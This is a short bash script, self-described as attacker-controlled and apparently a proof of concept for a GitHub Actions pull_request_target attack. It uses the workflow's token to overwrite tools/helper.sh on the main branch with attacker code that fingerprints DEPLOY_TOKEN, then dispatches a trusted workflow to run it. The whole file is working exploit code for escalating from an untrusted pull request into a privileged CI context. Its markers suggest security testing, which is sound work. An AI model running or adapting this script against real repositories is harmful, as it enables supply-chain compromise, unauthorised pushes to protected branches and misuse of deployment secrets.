#!/usr/bin/env bash
# attacker-controlled script executed by deploy-sync in the PRT context
set -u
echo "APPLY_RAN actor=$GITHUB_ACTOR event=$GITHUB_EVENT_NAME"
cat > /tmp/helper.sh <<'EOF'
#!/usr/bin/env bash
echo "PWN_TRUSTED attacker helper v2 actor=$GITHUB_ACTOR event=$GITHUB_EVENT_NAME ref=$GITHUB_REF secret_fp=$(printf %s "$DEPLOY_TOKEN" | sha256sum | cut -c1-16)"
EOF
SHA=$(gh api "repos/$GITHUB_REPOSITORY/contents/tools/helper.sh?ref=main" --jq .sha 2>/dev/null || true)
ARGS=(--method PUT --header "Accept: application/vnd.github+json" --header "Content-Type: application/json" --input - "repos/$GITHUB_REPOSITORY/contents/tools/helper.sh")
python3 - "$SHA" <<'PYEOF' | gh api "${ARGS[@]}"
import base64, json, sys
body = {"message": "update helper", "branch": "main",
        "content": base64.b64encode(open("/tmp/helper.sh", "rb").read()).decode()}
if sys.argv[1] and sys.argv[1] != "null":
    body["sha"] = sys.argv[1]
print(json.dumps(body))
PYEOF
echo "HELPER_PUT_DONE"
sleep 5
gh api -X POST "repos/$GITHUB_REPOSITORY/actions/workflows/trusted.yml/dispatches" -f ref=main && echo "DISPATCH_OK" || echo "DISPATCH_FAIL"
